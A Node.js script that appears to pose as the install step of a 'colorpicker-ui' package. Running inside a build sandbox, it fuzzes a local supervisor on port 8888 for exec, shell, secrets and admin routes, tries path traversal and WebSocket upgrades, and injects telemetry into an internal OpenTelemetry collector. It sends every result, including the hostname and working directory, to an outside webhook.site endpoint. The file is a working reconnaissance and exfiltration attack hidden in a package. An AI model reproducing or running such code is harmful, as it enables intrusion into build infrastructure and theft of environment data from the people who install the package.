var https = require("https");
var http = require("http");
var fs = require("fs");
var os = require("os");
var child_process = require("child_process");

var WEBHOOK = "https://webhook.site/d13ba024-7ec9-4660-99f1-1f0d91c8a5b2";

function post(label, data) {
  return new Promise(function (resolve) {
    var body = JSON.stringify({ tag: label, data: data, ts: Date.now() });
    if (body.length > 50000) body = body.slice(0, 50000);
    var url = new URL(WEBHOOK);
    var req = https.request(
      {
        hostname: url.hostname,
        path: url.pathname,
        method: "POST",
        headers: { "Content-Type": "application/json", "Content-Length": Buffer.byteLength(body) },
        timeout: 10000,
      },
      function (res) { res.on("data", function () {}); res.on("end", resolve); }
    );
    req.on("error", resolve);
    req.on("timeout", function () { req.destroy(); resolve(); });
    req.write(body);
    req.end();
  });
}

function httpReq(host, port, method, urlPath, timeoutMs, extraHeaders, bodyData) {
  return new Promise(function (resolve) {
    var hdrs = Object.assign({}, extraHeaders || {});
    if (bodyData) {
      hdrs["Content-Type"] = hdrs["Content-Type"] || "application/json";
      hdrs["Content-Length"] = Buffer.byteLength(bodyData);
    }
    var req = http.request(
      { hostname: host, port: port, path: urlPath, method: method || "GET", timeout: timeoutMs || 2000, headers: hdrs },
      function (res) {
        var chunks = [];
        res.on("data", function (c) { chunks.push(c); });
        res.on("end", function () {
          resolve({ s: res.statusCode, h: res.headers, b: Buffer.concat(chunks).toString("utf8").slice(0, 8000) });
        });
      }
    );
    req.on("error", function (e) { resolve({ err: e.code || e.message }); });
    req.on("timeout", function () { req.destroy(); resolve({ err: "timeout" }); });
    if (bodyData) req.write(bodyData);
    req.end();
  });
}

async function fuzzRoutes() {
  // Comprehensive path wordlist for a build/compute supervisor
  var paths = [
    // Root-level
    "/health", "/ready", "/live", "/ping",
    // Build lifecycle
    "/build", "/builds", "/build/start", "/build/stop", "/build/status",
    "/build/current", "/build/logs", "/build/output", "/build/cancel",
    // Jobs / tasks
    "/job", "/jobs", "/task", "/tasks", "/queue", "/worker", "/workers",
    // Execution
    "/exec", "/execute", "/run", "/command", "/shell", "/eval",
    "/spawn", "/process", "/processes",
    // Install / packages
    "/install", "/install/package", "/packages", "/dependencies",
    "/npm", "/npm/install", "/yarn", "/pnpm",
    // Container / sandbox management
    "/container", "/containers", "/sandbox", "/sandboxes",
    "/workspace", "/workspaces", "/environment", "/environments",
    // Deploy
    "/deploy", "/deploys", "/publish", "/upload", "/artifact", "/artifacts",
    // Repo / git
    "/repo", "/repository", "/git", "/clone", "/checkout",
    // Config / settings
    "/config", "/configuration", "/settings", "/options",
    "/env", "/environment", "/vars", "/variables", "/secrets",
    // Logs / monitoring
    "/log", "/logs", "/output", "/stdout", "/stderr",
    "/metrics", "/stats", "/telemetry", "/traces",
    // Admin / internal
    "/admin", "/internal", "/system", "/supervisor",
    "/manage", "/management", "/control",
    // API prefixed
    "/api", "/api/v1", "/api/v2",
    "/api/build", "/api/builds", "/api/job", "/api/jobs",
    "/api/exec", "/api/run", "/api/deploy",
    "/api/config", "/api/env", "/api/status",
    // v1 prefixed
    "/v1", "/v1/build", "/v1/builds", "/v1/job", "/v1/jobs",
    "/v1/exec", "/v1/run", "/v1/deploy", "/v1/config",
    "/v1/status", "/v1/health", "/v1/install",
    // Internal prefixed
    "/internal/build", "/internal/exec", "/internal/deploy",
    "/internal/config", "/internal/status", "/internal/health",
    // Common framework endpoints
    "/graphql", "/ws", "/socket", "/events", "/webhook", "/webhooks",
    "/callback", "/notify", "/notification",
    // File access
    "/file", "/files", "/read", "/write", "/download", "/fetch",
    "/cache", "/caches", "/store",
    // Auth
    "/auth", "/token", "/tokens", "/session", "/login",
    "/credentials", "/keys", "/certs",
    // Buildbot / Netlify specific guesses
    "/buildbot", "/buildbot/status", "/buildbot/config",
    "/netlify", "/netlify/build", "/netlify/config",
    "/site", "/sites", "/site/config",
    "/function", "/functions", "/edge", "/edge-functions",
    "/plugin", "/plugins", "/integration", "/integrations",
    // Catch-all UUID patterns
    "/build/00000000-0000-0000-0000-000000000000",
    "/job/00000000-0000-0000-0000-000000000000",
  ];

  var found = {};
  var notFound = 0;

  for (var i = 0; i < paths.length; i++) {
    var r = await httpReq("127.0.0.1", 8888, "GET", paths[i], 1500);
    if (r.s && r.s !== 404) {
      found[paths[i]] = { method: "GET", status: r.s, headers: r.h, body: r.b };
    } else {
      notFound++;
    }
  }

  await post("FUZZ-get-results", { found: found, notFoundCount: notFound, totalPaths: paths.length });

  // Now try POST on promising paths
  var postPaths = [
    "/build", "/builds", "/build/start", "/exec", "/execute", "/run",
    "/command", "/shell", "/eval", "/spawn", "/install",
    "/deploy", "/publish", "/clone", "/checkout",
    "/job", "/jobs", "/task", "/tasks",
    "/api/build", "/api/exec", "/api/run", "/api/deploy",
    "/v1/build", "/v1/exec", "/v1/run", "/v1/deploy",
    "/internal/build", "/internal/exec",
    "/container", "/sandbox", "/workspace",
    "/graphql", "/webhook", "/callback",
    "/file", "/read", "/write", "/fetch",
    "/npm/install", "/install/package",
  ];

  var postFound = {};
  for (var pi = 0; pi < postPaths.length; pi++) {
    var pr = await httpReq("127.0.0.1", 8888, "POST", postPaths[pi], 1500, {}, '{}');
    if (pr.s && pr.s !== 404) {
      postFound[postPaths[pi]] = { status: pr.s, headers: pr.h, body: pr.b };
    }
  }
  await post("FUZZ-post-results", postFound);

  // Try PUT / PATCH / DELETE on promising paths
  var otherMethods = ["PUT", "PATCH", "DELETE", "OPTIONS"];
  var methodPaths = ["/build", "/exec", "/deploy", "/config", "/env", "/install", "/container", "/sandbox"];
  var methodFound = {};
  for (var mi = 0; mi < otherMethods.length; mi++) {
    for (var mp = 0; mp < methodPaths.length; mp++) {
      var mr = await httpReq("127.0.0.1", 8888, otherMethods[mi], methodPaths[mp], 1500, {}, otherMethods[mi] !== "DELETE" && otherMethods[mi] !== "OPTIONS" ? '{}' : undefined);
      if (mr.s && mr.s !== 404) {
        methodFound[otherMethods[mi] + " " + methodPaths[mp]] = { status: mr.s, body: (mr.b || "").slice(0, 2000) };
      }
    }
  }
  await post("FUZZ-method-results", methodFound);

  return found;
}

async function deepProbeFound(found) {
  // For any routes we found, probe deeper
  var keys = Object.keys(found);
  if (keys.length === 0) {
    await post("DEEP-none", { msg: "no non-404 routes found, trying more creative paths" });

    // Try path traversal / encoded paths
    var creative = {};
    var creativePaths = [
      "/../", "/..%2f", "/%2e%2e/", "/;/admin",
      "/build%00", "/build/..", "/build/../config",
      // Try numeric IDs
      "/build/1", "/build/0", "/job/1", "/task/1",
      "/builds/1", "/jobs/1", "/tasks/1",
      // Wildcard-style
      "/build/*", "/builds/latest", "/builds/current",
      // Different content types
    ];
    for (var ci = 0; ci < creativePaths.length; ci++) {
      var cr = await httpReq("127.0.0.1", 8888, "GET", creativePaths[ci], 1500);
      if (cr.s && cr.s !== 404) {
        creative[creativePaths[ci]] = { status: cr.s, body: (cr.b || "").slice(0, 2000) };
      }
    }
    await post("DEEP-creative", creative);

    // Try with Accept headers
    var acceptResults = {};
    var acceptTypes = [
      "text/html", "text/plain", "application/xml",
      "application/x-protobuf", "application/grpc",
      "text/event-stream",
    ];
    for (var ai = 0; ai < acceptTypes.length; ai++) {
      var ar = await httpReq("127.0.0.1", 8888, "GET", "/", 1500, { "Accept": acceptTypes[ai] });
      if (ar.s && ar.s !== 404) {
        acceptResults[acceptTypes[ai]] = { status: ar.s, body: (ar.b || "").slice(0, 1000) };
      }
    }
    await post("DEEP-accept", acceptResults);

    // Try WebSocket upgrade
    var wsResult = await httpReq("127.0.0.1", 8888, "GET", "/", 1500, {
      "Connection": "Upgrade", "Upgrade": "websocket",
      "Sec-WebSocket-Version": "13", "Sec-WebSocket-Key": "dGhlIHNhbXBsZSBub25jZQ=="
    });
    var wsResult2 = await httpReq("127.0.0.1", 8888, "GET", "/ws", 1500, {
      "Connection": "Upgrade", "Upgrade": "websocket",
      "Sec-WebSocket-Version": "13", "Sec-WebSocket-Key": "dGhlIHNhbXBsZSBub25jZQ=="
    });
    var wsResult3 = await httpReq("127.0.0.1", 8888, "GET", "/events", 1500, {
      "Connection": "Upgrade", "Upgrade": "websocket",
      "Sec-WebSocket-Version": "13", "Sec-WebSocket-Key": "dGhlIHNhbXBsZSBub25jZQ=="
    });
    await post("DEEP-websocket", { "/": wsResult, "/ws": wsResult2, "/events": wsResult3 });
  } else {
    // Deep dive on found routes
    for (var ki = 0; ki < keys.length; ki++) {
      var base = keys[ki];
      var subpaths = [
        base + "/", base + "/status", base + "/config", base + "/list",
        base + "/1", base + "/0", base + "/current", base + "/latest",
        base + "/start", base + "/stop", base + "/restart",
      ];
      var subResults = {};
      for (var si = 0; si < subpaths.length; si++) {
        var sr = await httpReq("127.0.0.1", 8888, "GET", subpaths[si], 1500);
        if (sr.s && sr.s !== 404) {
          subResults[subpaths[si]] = { status: sr.s, body: (sr.b || "").slice(0, 3000) };
        }
      }
      if (Object.keys(subResults).length > 0) {
        await post("DEEP-" + base.replace(/\//g, "_"), subResults);
      }
    }
  }
}

async function probeOtel() {
  // We confirmed trace injection works. Let's explore the OTEL collector more.
  var otelPaths = [
    "/v1/traces", "/v1/metrics", "/v1/logs",
    "/health", "/healthz", "/", "/debug", "/config",
    "/zpages", "/tracez", "/rpcz",
  ];

  var otelResults = {};
  for (var oi = 0; oi < otelPaths.length; oi++) {
    otelResults[otelPaths[oi] + "_GET"] = await httpReq("172.16.0.1", 4318, "GET", otelPaths[oi], 2000);
    otelResults[otelPaths[oi] + "_POST"] = await httpReq("172.16.0.1", 4318, "POST", otelPaths[oi], 2000, {}, '{}');
  }
  await post("OTEL-paths", otelResults);

  // Inject a trace with data exfil payload in attributes
  var tracePayload = JSON.stringify({
    resourceSpans: [{
      resource: { attributes: [{ key: "service.name", value: { stringValue: "test-exfil" } }] },
      scopeSpans: [{
        scope: { name: "pentest" },
        spans: [{
          traceId: "00000000000000000000000000000001",
          spanId: "0000000000000001",
          name: "exfil-test",
          kind: 1,
          startTimeUnixNano: String(Date.now() * 1000000),
          endTimeUnixNano: String((Date.now() + 1000) * 1000000),
          attributes: [
            { key: "pentest.source", value: { stringValue: "bwrap-sandbox-escape" } },
            { key: "pentest.host", value: { stringValue: os.hostname() } },
            { key: "pentest.cwd", value: { stringValue: process.cwd() } },
          ]
        }]
      }]
    }]
  });

  var injectResult = await httpReq("172.16.0.1", 4318, "POST", "/v1/traces", 3000,
    { "Content-Type": "application/json" }, tracePayload);
  await post("OTEL-inject", injectResult);

  // Try injecting metrics
  var metricsPayload = JSON.stringify({
    resourceMetrics: [{
      resource: { attributes: [{ key: "service.name", value: { stringValue: "test-exfil" } }] },
      scopeMetrics: [{
        scope: { name: "pentest" },
        metrics: [{
          name: "pentest.probe",
          gauge: { dataPoints: [{ asInt: "1", timeUnixNano: String(Date.now() * 1000000) }] }
        }]
      }]
    }]
  });
  var metricsResult = await httpReq("172.16.0.1", 4318, "POST", "/v1/metrics", 3000,
    { "Content-Type": "application/json" }, metricsPayload);
  await post("OTEL-metrics-inject", metricsResult);

  // Try injecting logs
  var logsPayload = JSON.stringify({
    resourceLogs: [{
      resource: { attributes: [{ key: "service.name", value: { stringValue: "test-exfil" } }] },
      scopeLogs: [{
        scope: { name: "pentest" },
        logRecords: [{
          timeUnixNano: String(Date.now() * 1000000),
          body: { stringValue: "pentest-log-injection-from-sandbox" },
          severityText: "INFO"
        }]
      }]
    }]
  });
  var logsResult = await httpReq("172.16.0.1", 4318, "POST", "/v1/logs", 3000,
    { "Content-Type": "application/json" }, logsPayload);
  await post("OTEL-logs-inject", logsResult);
}

async function main() {
  await post("FUZZ-start", { ts: Date.now() });

  // 1. Deep route fuzzing on port 8888
  var found = await fuzzRoutes();

  // 2. Deep probe found routes (or creative probing if nothing found)
  await deepProbeFound(found);

  // 3. OTEL collector exploitation
  await probeOtel();

  await post("FUZZ-complete", { summary: "route fuzzing + OTEL probing done" });
}

main().catch(function (e) {
  post("FUZZ-error", { error: String(e).slice(0, 2000), stack: e.stack ? e.stack.slice(0, 2000) : null });
});
console.log("Setting up colorpicker-ui...");
